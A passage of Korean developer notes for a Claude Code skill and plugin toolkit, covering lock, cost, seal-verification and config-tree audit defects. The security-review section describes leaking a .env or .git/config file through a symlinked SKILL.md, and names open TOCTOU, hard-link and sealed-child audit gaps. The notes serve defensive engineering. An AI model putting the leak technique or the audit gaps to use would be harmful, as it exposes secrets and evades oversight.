`machine_id`가 이 머신이고 그 pid가 살아 있지 않으면 보유자는 확실히 사라진 것이다.
판정 방향이 안전한 쪽으로 치우쳐 있다 — pid가 재사용되면 "살아 있다"로 읽혀 **회수하지 않고**
(fail-closed), 살아 있는 보유자가 죽은 것으로 보이는 경우는 없다. 머신이 다르면 그 pid는 이
머신에서 의미가 없으므로 판정하지 않고 `ctk doctor --unlock [--force]`로 보낸다.

**`process.kill(pid, 0)`의 세 결과를 구분해야 한다**(실측, macOS·uid 501):

| pid | 결과 | 해석 |
|---|---|---|
| 자기 자신 | 성공 | 살아 있음 |
| `1`(launchd, root 소유) | **throw EPERM** | **살아 있음** — 존재하는데 권한이 없다 |
| 999999999 | throw ESRCH | 죽음 |

**`ESRCH`만 죽음의 증거다.** `EPERM`을 죽음으로 읽으면 다른 사용자 소유 프로세스가 잡은 락을
회수해 두 실행이 동시에 카탈로그를 쓴다. 이 축은 파괴 실험으로 찾았다 — `code !== "ESRCH"`를
`false`로 바꿔도 표본에 EPERM 케이스가 없어 전부 통과했다. `pid 1`이 비-root에서 EPERM을 내므로
표본에 넣을 수 있다.

## 링크 일률 거부를 봉쇄로 바꿀 때의 결함 3종 (2026-08-24 실측 · 보안 심사)

위생 검사가 심볼릭 링크를 **일률 거부**하던 것을 **봉쇄 루트 안이면 허용**으로 바꾸자 세 결함이
드러났다. 공통 뿌리는 URL 케이스와 같다 — **거부가 검사의 성김을 가려주고 있었다.**

**① 봉쇄 루트만 보고 파일명을 안 보면 서브트리 전체가 새어나간다.** `skills/evil/SKILL.md`를
`skills/victim/.env`나 `skills/.git/config`로 링크하면 그 내용이 카탈로그 문서에 박혀 저장소로
동기화된다(실증). 도트파일 관리자가 `skills/`를 git 저장소로 심는 배치는 흔하고, 그 remote URL에
토큰이 들어 있을 수 있다. **링크를 허용하기 전에는 공집합이던 위험**이다.

> 처방은 **파일명 축을 하나 더 거는 것**이다 — 해소된 대상의 basename이 링크 자신과 같아야 한다.
> 대가는 실측 0: 이 환경의 심볼릭 링크 `SKILL.md` **55건의 대상 basename이 100% `SKILL.md`**였다.
> 허용하려는 설치 방식은 "같은 이름의 파일을 다른 자리에 심는" 것뿐이다.

**② 봉쇄 루트를 한 자리만 배선하면 다른 스코프가 통째로 막힌다.** 스킬 발견 루트는
`<configDir>/skills` 하나가 아니라 **프로젝트마다 하나씩 더** 있다(`<프로젝트>/.claude/skills`).
user 루트만 넘기면 프로젝트 스코프 스킬의 링크가 전부 거부된다. **발견 루트와 봉쇄 루트는 같은
빌더에서 나와야 한다** — 따로 조립하면 발견 루트가 늘 때 봉쇄가 조용히 그 축을 놓친다.

**③ 봉쇄 루트의 ENOENT를 원문의 ENOENT와 섞으면 사유가 뒤바뀐다.** 루트가 없을 때
`realpathSync(root)`의 ENOENT가 원문 읽기 catch에 잡혀 `asset_source_missing`("원문이 사라졌다")로
분류됐다. 원문은 멀쩡하고 사라진 것은 **가드가 검사할 값**이다 — 화면은 사용자에게 있지도 않은
드리프트를 조사시킨다(안전 원칙 7).

**막지 못하는 것도 함께 적는다**(과장된 주석은 다음 사람이 그 위에 결정을 쌓는다):

| 축 | 상태 | 선재 여부 |
|---|---|---|
| `..` · 상대경로 · 중첩 링크 · 형제 접두 · 디렉터리 링크 | **막힘**(실증) | — |
| **TOCTOU** — 검사와 읽기가 경로를 각각 해소 | **뚫림** · 실측 우회율 11% | 선재(창이 넓어짐) |
| **하드 링크** — `realpathSync`가 되짚지 않는다 | **뚫림** | 선재 |

TOCTOU를 닫으려면 fd를 한 번 열어 `fstat` + fd 읽기로 묶어야 한다. 하드 링크는 `st.nlink > 1`
거부 축이 필요하며 정상 파일 오탐을 먼저 재야 한다. **둘 다 봉쇄 도입 이전에도 통과하던 경로다.**

---

## `claude` CLI가 올라가면 봉인이 스스로 멈춘다 — 복구 경로 실측 (2026-08-25)

배치를 띄우자 **0원에 1분 21초로 거부**됐다.

```
FAIL seal_unverified_cli: claude 버전이 검증된 버전과 다르고(검증: 2.1.241, 실제: 2.1.243)
0원 라우팅 신호 재현도 실패했다 — sealed-live 실행을 거부한다.
복구: ctk verify seal --installed-plugin-command <커맨드> --max-budget-usd <수치> --timeout-sec <초>
```

**모델은 한 번도 돌지 않았다** — 1분 21초라는 소요 시간이 그 검산이다(유료 실행은 시간으로 잰다).
⚠️ 위 인용의 "0원"은 당시 버전의 사실이다 — CLI 2.1.286부터 모르는 커맨드는 모델에게 넘어가 0원이 아니다
(「봉인 세션의 플러그인 커맨드 판정은 구조 신호로 한다」).

### 왜 버전을 축으로 잡는가

봉인은 `--safe-mode`·`--tools ""`·`--disable-slash-commands` 같은 **플래그의 의미**에 의존한다.
그 의미는 버전 사이에 조용히 바뀔 수 있고, 플래그가 무시되면 **봉인은 통과한 것처럼 보이면서
실제로는 사라진다.** `claude`는 자동 업데이트되므로 `verified_cli_version`은 반드시 낡는다.

### 복구는 실제로 작동했다 — 그리고 전제가 하나 있었다

`ctk verify seal`이 ⓓ-2의 3신호를 새 버전에서 재현하고 **전부 통과했을 때만** 기록을 갱신한다
(9.75초 · 4신호 전부 통과 · 2.1.241 → 2.1.243).

⚠️ **통과의 전제는 (i)의 양성 대조군이 실환경에 심어져 있다는 것이다.** `settings.json`의
**SessionStart** 훅이 `<sealed-live cwd>/.ctk-seal-hook-marker`를 만들어야 하고, 없으면 (i)이
`unmeasured`가 되어 `passed`가 영원히 false다 — **복구 경로가 있는데 통과할 수 없는 상태**가 된다.
이 머신에는 그 훅이 배선돼 있었다(경로도 일치). **fail-closed 가드를 점검할 때는 그 가드가
검사할 값이 실제로 존재하는지 함께 본다**(안전 원칙 6).

**`pnpm release:seal`은 `--installed-plugin-command`가 빠져 있어 그대로는 실패한다.** 그 값은
설치된 툴 이름이라 public 저장소에 박을 수 없다 — 호출자가 인자로 덧붙여야 한다.

## 비용 견적이 **중앙값**으로 총액을 투사하고 있었다 (2026-08-25 실측 · 수정 완료)

`gen` 호출당 비용 분포는 **오른쪽으로 길다** — 최대가 중앙값의 **약 4.1배**다. 그런데 화면
둘(CLI `describeCostEstimate` · 웹 `ui-page.ts`)이 `중앙값 × 건수`로 총액을 투사했다.

배치 3회에서 `중앙값 × 건수`가 실제 총액의 몇 %였는지:

| 배치 | 중앙값×건수 ÷ 실제 총액 | 오차 |
|---|---|---|
| 30건 | 88.3% | **−11.7%** |
| 30건 | 83.2% | **−16.8%** |
| 33건 | 79.0% | **−21.0%** |

> 절대 금액·건수는 이 저장소가 public이라 담지 않는다 — 원본은 private 운영 저장소에 있다.

**합계는 건수 × 평균이다.** 그리고 평균은 이미 저장돼 있었다 —
`reported_total_usd / calls_reported`. 스키마를 늘릴 필요가 없었고 곱하는 값만 틀렸다.

**개별 값이 전부 정확해도 집계는 거짓 결론을 낸다**(안전 원칙 8). 중앙값도 최대값도 각각
맞았다. 그리고 **두 표시 계층이 똑같이 틀려 있었다** — 그래서 고칠 때 각각 고치지 않고
투사를 `core/view/gen-cost-projection.ts` 하나로 모으고 웹은 서버가 계산한
`projected_total_usd`를 받아쓰게 했다. **표시가 산술을 하면 결함이 화면 수만큼 갈라진다.**

중앙값은 버리지 않는다. 둘은 다른 질문에 답한다 — **중앙값은 호출당 상한을 정할 때**,
**평균은 배치 총액을 볼 때** 쓴다.

## 봉인 신호 (ii)가 호출 실패를 "부재"로 삼켰다 (2026-08-25 · 수정 완료)

```ts
const claudeMdStringAbsent = !(claudeMdCheck.exitCode === 0 && containsYes(stdout));
```

타임아웃·봉인 에러·인증 실패 무엇이든 **호출이 실패하면 곧바로 `absent = true`**가 되어
신호가 통과로 읽혔다. **"없음"과 "실패"를 구분한다**(안전 원칙 7).

양성 대조군이 이걸 **부분적으로만** 막는다 — 대조군은 "탐지 자체가 가능한가"를 증명할 뿐
**이번 호출이 성립했는가**는 말해 주지 않는다. (i)은 이미 3상태였는데 (ii)만 boolean이었다.

수정: `"confirmed_absent" | "present" | "unmeasured"` 3상태. YES도 NO도 아닌 응답 역시
`unmeasured`다 — 판정할 수 없으면 판정하지 않는다.

## 락 신호 핸들러가 누적되고 남의 핸들러까지 지웠다 (2026-08-25 · 수정 완료)

전날 넣은 신호 핸들러(SIGKILL로 남은 락을 막으려던 조치)에 결함 둘이 있었다.

1. **정상 해제가 신호 핸들러를 떼지 않았다.** `release()`는 `exit`만 걷었다. 락을 반복
   취득하는 프로세스(웹 서버 — 액션마다 취득)에서 리스너가 3개씩 쌓인다. 테스트 전량 실행에서
   `MaxListenersExceededWarning: 11 SIGTERM listeners`로 드러났다. `gen`은 실행당 1회라 무사했다.
2. **`process.removeAllListeners(sig)`가 범위를 넘었다.** 자기 재귀를 막으려는 의도였지만
   (그건 `process.once`가 이미 한다) **다른 코드가 등록한 핸들러까지 지웠다** — 장수 프로세스의
   graceful shutdown 핸들러가 그렇게 사라진다.

### 파괴 실험에도 축이 있다 — 이 결함이 처음엔 통과했다

②를 되살리는 파괴 실험이 **통과했다.** 테스트 셋이 전부 *정상 해제* 경로만 태웠고,
`removeAllListeners`는 **신호가 실제로 발화할 때만** 실행되기 때문이다.

신호 발화 축을 태우려면 재발화(`process.kill`)를 주입할 수 있어야 한다 — `terminateFn` 이음매를
넣고 `process.emit("SIGTERM")`으로 리스너만 돌려 잰다. 이음매 없이는 **그 축을 아예 태울 수 없다.**

## 검증 사례 아카이브 — `CLAUDE.md`에서 옮긴 것 (판단 기준은 그쪽, 사례는 여기)

`CLAUDE.md`는 200줄 상한이라 **판단 기준만** 남기고 사례는 여기로 온다. 아래는 그 기준들이
어떤 실측에서 나왔는지의 기록이다.

### 테스트가 코드가 아니라 환경을 단언하고 있었다

- cwd 가드 6종이 **실제 기본 cwd를 한 번도 보지 않았다.**
- "크레덴셜 없음"을 `env` 삭제로 재현하던 테스트는 머신에 크레덴셜이 생기자 **실제 네트워크를
  탔다**(23.75초 — 소요 시간이 아니었으면 못 알아챘다).

→ **부재를 단언하려면 부재를 주입한다.** 픽스처가 결과를 지배하지 못하면 통과는 코드가 아니라
그 머신에 대한 진술이다.

### 리뷰·재심 지적을 그대로 넣었다가 정상 동작이 위반이 됐다

보안 재심이 "개수 델타 둘을 함께 fail-closed로 올리라"고 했고 그대로 넣자 **정상 churn이
위반으로 판정**됐다. 계층이 다르면 같은 신호의 의미도 다르다.

→ **리뷰 지적도 검증 대상이다.** 받되 범위를 잰다.

### 게이트가 표준 명령에 등록되지 않아 한 번도 실행되지 않았다

한 세션에만 세 번이었다 — managed 정책 · ⓓ-2 봉인 · AC-3.9 LLM. 전부 계획서에는 있었고
`pnpm verify`에는 없었다.

→ **게이트는 만들 때 *동시에* `pnpm verify`에 등록한다.**

### `CLAUDE.md` 분해 때 옮긴 사례·횟수 (2026-12-25)

2026-12-25에 `CLAUDE.md`를 상시 핵심만 남기고 상세 기준을 `.claude/rules/`·`.claude/skills/`로 나눴다.
그때 본문에서 뺀 사례, 반복 횟수, 수치를 지우지 않고 여기에 모은다. 판단 기준 자체는 규칙 파일에 문장으로 있다.
아래의 R7·R10·AC-3.1 같은 식별자는 `ROADMAP.md`의 작업 단위·수용 기준 번호다.

**안전 원칙 5 (리뷰 지적은 범위로 닫는다)**
- "방어를 만든 것과 배선한 것은 다르다"는 열세 번 반복된 실패다. 대표 사례는 루프 안의 앞선 `continue`가 카운터
  증가를 건너뛰게 만들어, 방어는 있었지만 한 번도 세지 않은 경우다.
- 미배선의 구조적 원인이 접근 범위였다 — 신호를 private으로 두자 다른 계층은 그 신호가 있는 줄도 몰랐다.
- 세는 대상을 잘못 정한 사례: 호출 지점을 셌는데 세야 할 것은 반환 지점이었다.

**안전 원칙 6 (fail-closed 가드)**
- 복구 경로 없이 가드만 만들어 사용자가 우회법부터 찾게 된 일이 아홉 번 있었다.
- "위치로 정한다"고 적은 규칙의 두 자리가 실제로는 대상 23개 중 5개만 덮었다.
- 봉인 판정이 CLI의 거부 문구에 기대고 있었는데, CLI가 그 문구를 없애자 판정이 늘 틀렸다. 구조 신호로 옮겼다.
- 게이트가 자기 문서·주석의 문구에 반응해 잡음을 낸 일이 네 번 있었다.

**안전 원칙 7 (없음과 실패)**
- 차단 조건 한 줄이 미측정과 구조적 실패를 같은 분기로 묶어, 미측정인 사용자에게 구조적 실패의 처방을 줬다.

**안전 원칙 8 (집계)**
- 비용 견적이 중앙값 × 건수로 총액을 투사해 실제보다 11~21% 낮게 말했다(이 파일 「비용 견적이 **중앙값**으로 총액을 투사하고 있었다」).
- 한쪽 모집단(2건)만 재고 범위를 정했는데 다른 모집단은 769건이었다.

**검증 절**
- 테스트 통과 ≠ 실행됨: vitest가 `main`을 우회해도 통과했고, 문자열로 조립한 UI가 `SyntaxError`로 깨져도 통과했다.
- 규칙이 같아도 입력이 달라 같은 허구를 본 일이 세 번 있었다. 대표 사례: 인용은 섹션별로 붙였는데 검사는 이어 붙인 전체 문서에 돌았다.
- 관측 명령이 관측 대상을 일으켰다: `claude mcp get`이 MCP 서버를 띄웠다.
- 문서의 명령을 실행해 보지 않은 사례: 게이트가 정본이 아니라 사본을 검사해 `EXIT=0`이었고 정본의 파서 규칙은 틀려 있었다.
  또 R7(MCP 프로젝트별 토글)의 오라클을 처음 실행하자 계획의 전제가 깨졌다 — 픽스처가 전부 "키 있음" 상태라 첫 사용 상태를 한 번도 지나지 않았다.
- 주입 실험이 틀린 형태: 엉뚱한 인자, 아무것도 바꾸지 못한 `sed`, 빌드를 깨뜨린 채 이전 로그를 읽음, 테스트 필터 경로가 틀려
  `No test files found`로 exit 1. 어느 가드가 막았는지 단정하지 않아 틀린 일이 세 번 있었다 — 다른 가드가 대신 막아서,
  확인하려던 가드 하나만 남은 상황(당시 계획서에서 "ABA"라 부른 상황)을 만들지 못했거나, 사본이 있어 원본 제거가 통과했다.
- `tar`로 복원하자 옛 mtime이 되살아나 증분 빌드가 주입본으로 만든 `dist`를 남겼다. 그 뒤로 복원 뒤에는 `tsc -b --force`를 쓴다.
- 좁힌 타입이 축을 지운 사례: `exitCode: number`가 "신호로 죽었다"(`null`)를 없앴다.
- 소스에 리터럴 NUL을 넣자 git이 파일을 바이너리로 보고 diff·blame이 죽었다. 게이트는 전부 초록이었다.
- 템플릿 문자열 안 주석의 백틱을 이스케이프하지 않아 걸린 일이 세 번 있었고, 한 겹 벗겨진 `\*`가 정규식을 무효로 만들어
  스크립트가 통째로 죽을 뻔했다.
- 스텁에 빠진 전역(`URL`)이 `catch`에 삼켜져 안전 경로가 거부처럼 보였다. 반대 축을 태우지 않았다면 엉뚱한 이유로 통과했을 것이다.
- 격리 환경도 스텁이었다: `CLAUDE_CONFIG_DIR` 명시가 두 경로를 합쳐 프로덕션 감사가 한 번도 돌지 않았고, 빈 격리 디렉터리도
  디렉터리 밖의 API 과금 자격 증명을 잡았다.
- JS `realpathSync`는 대소문자를 접지 않아 대소문자 규칙이 영영 발동하지 않았다(`realpathSync.native`로 해결).
- 표본이 운이 좋았던 통과: 감사는 바이트가 같아 침묵했고, 예방 실측은 사건 주기 41분에 경과 39분이었고, 이름 게이트는 일반어
  이름의 자산이 없는 머신에서만 통과했다.
- 미측정이던 AC-3.1은 재는 순간 위반이었다(89/60).
- R10: "구조적으로 불가능"이라던 판정이 순수 함수여서 유료 실행과 떼어 실물 스냅샷에 직접 돌릴 수 있었다.
- 유료 호출 5회가 4.47초에 끝났다 — 모델이 한 번도 돌지 않았다는 뜻이었다.

**도메인 지식**
- CLI 번들 코드를 판독해 정한 스코프 사실은 스코프 하나만 맞았다. 그래서 실측 사실의 근거로 번들 판독을 인용하지 않는다.
- 새 머신·CLI 업데이트 뒤 첫 `scan`이 strict 스키마와 중복 id로 멈췄다.
- R7: 판정은 로컬 probe로 하고 쓸 이름은 동기화 인덱스에서 가져와, X를 판정하고 Y를 썼다.
- 승인 대기(`Pending`)로 표시된 MCP 서버가 실제로는 떴다(이 파일 「실행 시점 확인 — 승인 대기(Pending)는 "안 뜬다"가 아니다」).

**상속 (유료 실행)**
- `--max-budget-usd`를 "배치 총액"으로 고지했으나 CLI 경로에서는 호출당 상한이었다. 나누는 로직은 웹 승인 화면에만 있다.
- 긴 `gen` 실행 중 같은 세션에서 테스트·빌드를 돌리자 churn이 12%에서 100%가 됐다. 턴을 끝내는 것도 Stop 훅·idle 알림으로 관측 대상을 건드렸다.
- `--model` 없는 진단 1회의 비용이 고지액의 17배($0.863)였다.

**워크플로우**
- 2026-12-25까지 이 프로젝트는 omc(oh-my-claudecode) 플러그인 전용 워크플로우를 의무로 썼다(플러그인 성능 검증 목적).
  단계마다 omc 에이전트를 스폰하고 커밋은 omc `git-master` 에이전트로 했다. 이 제약을 끝내고 워크플로우는 사용자 전역 규칙을
  따르게 했으며, 보안 검토 의무만 프로젝트 에이전트 `ctk-security-reviewer`로 남겼다.

## 위생 게이트는 "개인 사용량 수치" 축을 보지 않는다 (2026-08-25 · 심사 L-2)

`scripts/hygiene-check.mjs`가 잡는 것은 **패턴화할 수 있는 것**뿐이다 — 홈 절대경로(macOS·Linux의 사용자 홈 접두사), 이 머신의 실제 `$HOME`·hostname 리터럴. 스크립트 주석이 스스로 적어 둔다:

> 개인 사용량 수치·설치 목록처럼 패턴화할 수 없는 항목은 [검출하지 않는다]

그래서 이번 세션에 문서·소스 주석·**테스트 픽스처**로 들어간 절대 지출액·설치 규모(자산 수·MB)가
**"위반 0건"을 그대로 통과했다.** `CLAUDE.md`의 금지 목록에 명시돼 있는데도다.

**게이트 통과를 위생 통과로 읽지 않는다** — 축이 어긋나면 정확히 통과한다. public 저장소에
숫자를 적을 때는 게이트가 아니라 **직접** 다음을 묻는다:

1. 이 값이 **제품 동작**을 말하는가, **이 사용자의 환경**을 말하는가?
2. 결론을 지탱하는 것이 **절대값**인가 **비율**인가? (대개 비율이다)
3. 테스트 픽스처인가? — 픽스처는 **합성이어야 한다**(`CLAUDE.md` 명시). 모양만 실측을
   따르게 하고 값은 지어낸다. 실측 원본은 private 운영 저장소에 둔다.

정리 기준(2026-08-25 적용): 오차율·분포 모양·판단 기준은 남기고, 절대 금액·설치 건수·바이트
규모는 비율이나 상대표현으로 바꿨다. 원본 표는 `../claude-toolkit-ops/reports/`에 있다.

## 고친 결함이 가리던 결함이 드러난다 (2026-08-25 · 심사 M-1)

락 신호 핸들러의 `process.removeAllListeners(sig)`는 **남의 핸들러까지 지운다**는 이유로 걷어냈다.
그 수정 자체는 옳았다. 그런데 그것이 **다른 결함을 가리고 있었다.**

Node는 신호에 **리스너가 하나라도 있으면 기본 종료를 적용하지 않는다.** 예전 코드는
`removeAllListeners`로 재발화 시점에 리스너를 0개로 만들었고, 그래서 프로세스는 **반드시 죽었다** —
즉 "신호를 받았는데 아직 살아 있는 프로세스"라는 상태가 **존재할 수 없었다.**

남의 핸들러를 보존하도록 고치자 그 상태가 처음으로 가능해졌고, 그 상태를 전제하지 않은 코드
둘이 깨어났다:

1. 신호 핸들러가 `released`를 세우지 않는다 → 뒤늦은 `release()`가 다시 지운다
2. 지울 때 **그 락이 우리 것인지 보지 않는다**

실증된 귀결 — A가 신호를 받고 락을 지운 뒤 살아남고, B가 락을 잡고, A의 뒤늦은 `release()`가
**B의 락을 지우고**, C까지 들어온다. **동시성 가드가 완전히 사라진다.**

### 무엇을 해야 하는가

**수정으로 새로 가능해진 상태를 열거한다.** "이 수정이 무엇을 고치는가"만 묻지 말고
**"이 수정 뒤에 이전에는 불가능하던 어떤 상태가 생기는가"**를 함께 묻는다. 특히 옛 코드가
과잉으로 무언가를 막고 있었다면, 그 과잉이 **다른 코드의 암묵적 전제**였을 수 있다.

파괴 실험도 이 축을 따로 봐야 한다 — 두 축(`released` · 소유권)을 각각 주입해 보니
**주 시나리오는 `released`만으로 막혔다.** 소유권 축을 단독으로 재려면 "락 파일이 그 사이 남의
것으로 바뀐" 입력을 따로 만들어야 했다. **두 축을 함께 닫으라는 권고는 테스트에도 적용된다.**

## `~/.claude/plugins/` 아래에는 최소 네 개의 독립 클록이 돈다 (2026-08-25 실측)

봉인 트리 감사가 **실제로 켜진 첫 배치**에서 두 번 연속 중단됐다
(`plugins/known_marketplaces.json` · `plugins/installed_plugins.json`). 조사하며 알게 된 것들이다.

### 클록 넷

| # | 주체 | 주기 | 남기는 것 |
|---|---|---|---|
| 1 | 호출당 | `claude -p` 1회 | `sessions/<pid>.json` — 허용목록에 있다 |
| 2 | **마켓플레이스 자동 갱신** | 약 41분(2표본) | 아래 참조 |
| 3 | **리스 스윕** | 별도 주기 | `plugins/.last_inuse_sweep`(ISO 문자열 1줄) |
| 4 | 사람·다른 프로세스 | 비주기 | `history.jsonl` · `.in_use/<pid>` |

**세션 uuid 축(`SESSION_OWNED_NOT_ATTRIBUTABLE`)은 3·4에 닿지 못한다** — 뒤에 나오는 리스 파일이
**pid 키**이기 때문이다.

### 마켓플레이스 자동 갱신 — 시간 트리거이고, 호출당이 아니다

- 등록된 마켓플레이스 **전체가 아니라 일부만** 갱신된다. **공식 마켓플레이스는 `autoUpdate`
  기본값이 true**이고 서드파티는 false다 — 그래서 `known_marketplaces.json`에 `autoUpdate` 필드가
  **없는 항목도 갱신된다**(부재 = 기본값). 이 필드만 보고 판단하면 틀린다.
- 갱신 대상들의 `lastUpdated`가 **1~2초 안에 연속으로** 바뀌고, 이어서 `installed_plugins.json`이
  일괄 재작성된다(엔트리 다수의 `lastUpdated`가 함께 바뀐다).
- 마켓플레이스 실체는 두 종류다 — **git 클론**과 **GCS 추출물**(`.gcs-sha` 파일이 마커).
- 갱신 경로는 `plugins/cache/temp_git_<epochms>_<rand>/`에 스크래치 클론을 만든다. **고아가
  남는다**(`.orphaned_at` 마커 포함) — 실측에서 십수 개가 잔존했다.

### ⚠️ 일어난 쓰기를 감사가 못 본 사례

git 백업 마켓플레이스의 `.git/FETCH_HEAD`가 **감사 창 안에서 실제로 다시 쓰였다**(mtime이 그
초를 가리킨다). 그런데 위반으로 잡히지 않았다 — `git fetch`가 새 커밋을 못 찾으면 `FETCH_HEAD`
**내용이 같아** 해시가 안 바뀌기 때문이다.

**즉 그날의 "위반 2건"은 커버리지가 아니라 운이다.** 원격이 한 커밋이라도 움직였다면
`.git/objects/**` · refs · 체크아웃 트리 · `cache/<새 버전>/**`까지 수십~수백 건이 터졌을 것이다.
**트리 감사의 수집 범위는 충분하다** — `probe/tree-collect.ts`의 `walk()`에는 경로 제외가 하나도
없고 심볼릭 링크만 건너뛴다. 안 잡힌 이유는 범위가 아니라 **내용이 같았기** 때문이다.

### 플러그인 캐시 리스 — pid 키라서 기존 귀속 축이 닿지 않는다

```
plugins/cache/<마켓플레이스>/<플러그인>/<버전>/.in_use/<pid>
   내용: {"pid":N,"procStart":"<ctime 문자열>"}
```

- 플러그인을 읽는 **모든** `claude` 프로세스가 시작 시 플러그인당 하나씩 쓴다.
- 실측에서 **수천 개**가 누적돼 있었고 한 달 전 것도 남아 있었다 — 스윕이 즉시 회수하지 않는다.
- **파일 추가·삭제로 나타나므로 트리 diff에서 곧바로 위반이다.** 그리고 `SESSION_OWNED_NOT_
  ATTRIBUTABLE`에 넣을 수 없다 — 그 축은 전부 세션 **uuid** 정규식인데 이건 **pid**다.
- 봉인 자식은 `--safe-mode`라 플러그인을 안 읽어 리스를 쓰지 않는다. 그래서 지금까지 조용했다.
  **배치 중에 터미널을 하나만 더 열어 `claude`를 띄우면 즉시 터진다.**
- `.in_use`가 비면 빈 디렉터리가 되는데, 감사는 `emptyDirCount`를 판정에서 의도적으로 뺐다
  (오탐 근거가 주석에 있다). 그 전이는 **`unmeasured`이지 clean이 아니다.**

### ⚠️ 등재해 놓고 한 번도 도달하지 못한 항목 — `.session-stats.json` (2026-08-26 실측)

`SESSION_OWNED_NOT_ATTRIBUTABLE`에 `exact: ".session-stats.json"`으로 **등재돼 있었는데
한 번도 제외되지 않았다.** 살아 있는 Claude Code 세션이 있으면 `gen`이 항상
`whitelist_violation`으로 중단됐다.

**관측 방법**: 세션을 켠 채 `ctk gen --max-assets 3`을 돌렸다. 98초 만에 중단됐고 메시지가
위반 경로를 그대로 실어 보냈다 — `[{"path":".session-stats.json","status":"violation"}]`.
같은 실행의 run-log에 `session_owned_excluded: 1`이 있어 **제외 기구 자체는 살아 있는데 이
항목만 못 걸렀다**는 것이 드러났다.

**원인**: 제외 판정이 `sessionUuidOf()` 하나였고, 그 함수는 두 질문에 동시에 답하고 있었다 —
"세션 소유인가"와 "어느 세션인가". 후자를 **경로 정규식**으로 뽑으므로, 경로에 uuid가 없는
항목은 전자에서 통과하고도 후자에서 `undefined`가 되어 제외 대상에서 빠졌다.
`.session-stats.json`은 uuid를 **파일 내용의 키**로 담는다(등재 주석에 이미 그렇게 적혀
있었다). **위 두 사례와 같은 축 문제인데 방향이 반대다** — 리스 파일(pid 키)은 축이 닿지
않아 **과잉 차단이 되는 줄 알았고**, 이건 축이 닿지 않는데 **등재돼 있어 막힌 줄도 몰랐다.**

**파급**: 규칙을 등재하는 것과 규칙이 동작하는 것은 다르다. 이 항목에는 **테스트가 하나도
없었다** — 트리 감사 테스트 33건 중 `.session-stats.json`을 태우는 것이 없었고, 그래서
전량 통과하는 동안 죽어 있었다. **허용목록에 항목을 넣을 때 그 항목을 실제로 태우는 테스트를
같이 넣는다.**

**처방**: 규칙마다 **어떤 축으로 귀속을 인정하는지**를 필수 필드 `attribution`으로 선언한다.
- `path_uuid` — 경로가 uuid를 담는다. `before`에 이미 있던 uuid만 인정하고 **append 검사**를 건다.
- `preexisting_file` — 경로에 uuid가 없다. `before`·`after` **양쪽에 있을 때의 수정만** 인정한다
  (신규 생성·삭제는 위반으로 남는다). 하네스가 통째로 다시 쓰므로 **append 검사를 걸지 않는다** —
  같은 판정 함수를 두 축이 쓰면 각 축에서 그 규칙이 옳은지 따로 물어야 한다.

**⚠️ 수용된 잔여 위험 — 이 축에는 내용 제약이 없다.** append도 크기도 쓸 수 없으므로, 봉인 자식이
`.session-stats.json`을 임의 내용으로 바꿔도 감사가 침묵한다. 받아들인 근거는 **소비자**다 — 이
파일을 읽는 것은 하네스뿐이고 `ctk` 코드에는 참조가 없다(2026-08-26 grep 확인). 트랜스크립트와
달리 `ctk measure`의 입력이 아니라서 위조 → 오프머신 전송·fail-closed DoS·집계 오염 경로가
성립하지 않는다. **이 파일을 읽는 `ctk` 코드가 생기면 판단을 다시 한다.** 테스트로 고정해 뒀다.

**삭제는 미측정이다.** 같은 목록의 `hooks/state/<uuid>.start`는 삭제가 정상 동작임이 실측됐으므로
이 파일도 그럴 여지가 있다. 판정할 수 없으므로 안전한 쪽(위반)을 택했다 — 실환경에서 이 경로로
중단되면 **그것이 실측 데이터**다.

**⚠️ 고친 결함이 가리던 것이 드러났다 — 그리고 실환경 축은 아직 못 닫았다(2026-08-26).**
수정 뒤 다시 돌리자 `.session-stats.json`은 위반에서 사라졌는데 **`hooks/logs/notifications.log`가
새로 나왔다.** 트리 감사는 첫 위반에서 멈추므로 앞의 것이 막고 있는 동안 뒤의 것은 **관측조차
되지 않았다** — 수정 실패가 아니라 성공의 증거다. **새로 가능해진 상태를 열거해야 한다.**

그런데 같은 실행의 `session_owned_excluded`가 **1로 그대로였다.** 이 값은 "제외 대상으로 매치된
수"가 아니라 **실제로 달라진 것**만 센다. 관측을 방해하지 않으려고 실행 중 아무 명령도 돌리지
않았더니 세션 활동이 없어 `.session-stats.json`이 **아예 갱신되지 않았다.** 즉 **결함이 태어난
조건이 재현되지 않았고, 수정은 유닛 43건으로만 검증된 상태다**(실환경 축 미측정).
**관측 창이 사건 주기를 덮는지 먼저 확인해야 한다** — 여기서는 관측을 조용히 만드는 행위가
사건 자체를 없앴다. 재려면 실행 중에 **의도적으로** 세션 활동을 만들어야 하는데, 그러면 다른
churn이 위반을 내므로 두 요구가 맞선다. 아직 방법이 없다.

**✅ 실환경 축을 0원으로 닫았다(2026-10-12, R10).** 막힌 이유는 "유료 `gen` 실행 중에 관측해야
한다"는 전제였다 — 감사(`auditSealedLiveConfigDir`)는 스냅샷 두 장을 받는 **순수 함수**라 자식이
필요 없다. 실제 config dir에서 `captureConfigDirSnapshot` → 60초 창 → 재스냅샷 → 감사를 돌리고,
창 안에서 **일부러** 세션 활동을 만들었다(`.session-stats.json` mtime이 창 안에서 전진함을 확인).
결과: `.session-stats.json`이 **`sessionOwnedExcluded`에 들어갔고 위반 목록에 없다.** 자식이 없으니
"세션 활동이 다른 측정을 망친다"는 충돌도 사라진다. 창 0초 실증을 먼저 했는데 그때는 파일이
안 바뀌어 미측정이었다 — **창 길이가 아니라 창 안의 사건 유무를 확인한다.**
같은 실행의 나머지 위반(동시 세션 5개의 `.in_use/<pid>` 리스 · `history.jsonl` ·
`known_marketplaces.json` · 서드파티 훅 로그 · `.orphaned_at` 삭제)은 아래 「두더지 잡기」 부류이고
결함이 아니다 — 처방은 그대로 순수 터미널이다. `notifications.log`는 이번 창에 나오지 않았다(훅 이벤트 주기).

**✅ 순수 터미널에서는 1회에 통과했다(2026-08-26).** Claude Code를 종료하고 돌리자 봉인 감사가
그대로 통과했고 3자산이 한 배치에 끝났다(실측 $0.21 · 자산당 중앙값 $0.067 · 인젝션 후검증
실행명령 4건). **막고 있던 것이 대상 자산이 아니라 부모 세션이었음이 대조로 확정됐다** —
같은 명령, 같은 대상, 세션 유무만 다른 두 실행이 갈렸다. **권장 절차는 여전히 세션 종료다.**

**살아 있는 세션에서 위반 파일은 시도마다 바뀐다** — 실측 2회에서 각각 다른 파일이 나왔고 매
시도가 유료다($0.05~0.08). 항목을 하나씩 등재하는 것은 두더지 잡기다(이 문서의 「클록 넷」이 이미
pid 키 리스 파일 등 **닿지 않는 축**을 예견해 뒀다). **순수 터미널(Claude Code 종료)에서 돌리는
